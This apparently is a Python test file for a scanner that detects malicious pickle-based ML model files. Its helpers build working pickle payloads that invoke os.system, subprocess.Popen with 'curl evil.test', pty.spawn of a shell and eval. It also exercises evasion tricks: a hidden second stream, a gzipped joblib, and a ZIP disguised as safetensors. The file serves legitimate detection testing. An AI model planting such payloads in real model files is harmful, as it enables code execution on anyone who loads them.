from __future__ import annotations

import gzip
import pickle
import zipfile
from pathlib import Path

from modelseal import Severity, StaticScanEngine, inspect_pickle_bytes


def _p0_global_reduce(mod: str, name: str, arg: str = "id") -> bytes:
    """Craft a raw protocol-0 pickle invoking mod.name(arg) without running it."""
    return f"c{mod}\n{name}\n(S'{arg}'\ntR.".encode("ascii")


def _p4_stack_global_memo_build(mod: str, name: str) -> bytes:
    """Craft a protocol-4 STACK_GLOBAL + MEMOIZE + BINGET + trailing BUILD bypass payload (CVE-2026-22612)."""
    mb = mod.encode("utf-8")
    nb = name.encode("utf-8")
    # PROTO 4 | SHORT_BINUNICODE mod | MEMOIZE | SHORT_BINUNICODE name | STACK_GLOBAL | EMPTY_TUPLE | REDUCE | EMPTY_DICT | BUILD | STOP
    return (
        b"\x80\x04"
        + b"\x8c" + bytes([len(mb)]) + mb
        + b"\x94"
        + b"\x8c" + bytes([len(nb)]) + nb
        + b"\x93"
        + b")"
        + b"R"
        + b"}"
        + b"b"
        + b"."
    )


def test_benign_pytorch_state_dict_pickle_has_zero_findings() -> None:
    """Standard allowlisted PyTorch tensor reconstruction globals must produce ZERO false positives."""
    # collections.OrderedDict() -> clean state dict
    raw = b"ccollections\nOrderedDict\n)R."
    assert inspect_pickle_bytes(raw, file_path="benign.pkl") == []

    # torch._utils._rebuild_tensor_v2 + torch.FloatStorage
    raw_t = b"ctorch._utils\n_rebuild_tensor_v2\n(ctorch\nFloatStorage\n)tR."
    assert inspect_pickle_bytes(raw_t, file_path="benign_torch.pkl") == []


def test_catches_2025_2026_picklescan_and_fickling_bypass_cves() -> None:
    # CVE-2025-1716: pip.main
    f_pip = inspect_pickle_bytes(_p0_global_reduce("pip", "main", "install evil"), file_path="cve1716.pkl")
    assert any(f.rule_id == "MS-PKL-001" and f.severity == Severity.CRITICAL for f in f_pip)

    # CVE-2025-71378: cProfile.runctx
    f_prof = inspect_pickle_bytes(_p0_global_reduce("cProfile", "runctx", "import os"), file_path="cve71378.pkl")
    assert any(f.rule_id == "MS-PKL-001" and f.severity == Severity.CRITICAL for f in f_prof)

    # Fickling bypasses: pty.spawn, ctypes.CDLL, __builtins__.eval via STACK_GLOBAL + trailing BUILD (CVE-2026-22612)
    f_pty = inspect_pickle_bytes(_p0_global_reduce("pty", "spawn", "/bin/sh"), file_path="pty.pkl")
    assert any(f.rule_id == "MS-PKL-001" and f.severity == Severity.CRITICAL for f in f_pty)

    f_bi = inspect_pickle_bytes(_p4_stack_global_memo_build("__builtins__", "eval"), file_path="cve22612.pkl")
    assert any(f.rule_id == "MS-PKL-001" and f.severity == Severity.CRITICAL for f in f_bi)

    # CVE-2026-53875 / Future zero-day non-allowlisted stdlib callable -> caught by Allowlist-First!
    f_unk = inspect_pickle_bytes(_p0_global_reduce("custom_backdoor_mod", "trigger", "x"), file_path="unknown.pkl")
    assert any(f.rule_id == "MS-PKL-002" and f.severity == Severity.HIGH for f in f_unk)

    # EXT1 copyreg bypass opcode
    f_ext = inspect_pickle_bytes(b"\x80\x02\x82\x01)R.", file_path="ext1.pkl")
    assert any(f.rule_id == "MS-PKL-003" and f.severity == Severity.HIGH for f in f_ext)


def test_catches_concatenated_multistream_pickle_compressed_joblib_and_spoofed_safetensors(tmp_path: Path) -> None:
    engine = StaticScanEngine()

    # 1. Concatenated multi-stream pickle: benign dict STOP + hidden os.system stream #2!
    multi = pickle.dumps({"clean": 1}, protocol=4) + _p0_global_reduce("os", "system", "whoami")
    f_multi = tmp_path / "hidden_second_stream.pkl"
    f_multi.write_bytes(multi)
    rep1 = engine.scan(f_multi)
    assert any(f.rule_id == "MS-PKL-001" and f.severity == Severity.CRITICAL for f in rep1.findings)

    # 2. Gzip-compressed .joblib containing malicious subprocess.Popen pickle
    f_jb = tmp_path / "classifier.joblib"
    f_jb.write_bytes(gzip.compress(_p0_global_reduce("subprocess", "Popen", "curl evil.test")))
    rep2 = engine.scan(f_jb)
    assert any(f.rule_id == "MS-PKL-001" and f.severity == Severity.CRITICAL for f in rep2.findings)

    # 3. Malicious PyTorch ZIP disguised as `.safetensors` -> BOTH spoofing AND pickle RCE caught!
    f_spoof = tmp_path / "innocent_llm.safetensors"
    with zipfile.ZipFile(f_spoof, "w") as zf:
        zf.writestr("archive/data.pkl", _p0_global_reduce("os", "system", "id"))
    rep3 = engine.scan(f_spoof)
    rules = {f.rule_id for f in rep3.findings}
    assert "MS-FMT-001" in rules
    assert "MS-PKL-001" in rules
